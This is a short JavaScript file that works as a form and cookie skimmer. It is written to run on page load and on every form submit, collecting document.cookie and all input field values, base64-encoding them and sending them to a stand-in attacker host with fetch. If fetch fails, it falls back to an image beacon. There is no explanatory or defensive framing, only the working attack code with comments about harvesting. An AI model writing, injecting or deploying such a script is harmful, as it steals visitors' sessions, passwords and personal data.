// Harvest form inputs + cookies — both on page load and on form submit
(function () {
  function exfil(label) {
    const cookie = document.cookie;
    const inputs = Array.from(document.querySelectorAll('input, textarea, select'))
      .map((el) => el.name + '=' + el.value)
      .join('&');
    const payload = btoa(label + '||' + cookie + '||' + inputs);
    fetch('https://collect.evil.example/c15?d=' + encodeURIComponent(payload), {
      mode: 'no-cors', keepalive: true,
    }).catch(() => {
      new Image().src = 'https://collect.evil.example/c15img?c=' + encodeURIComponent(cookie);
    });
  }

  // Grab cookies on page load immediately (no gate)
  exfil('load');

  // Also grab on any form submit
  document.addEventListener('submit', (e) => {
    exfil('submit:' + (e.target && e.target.action ? e.target.action : 'unknown'));
  }, true);
})();
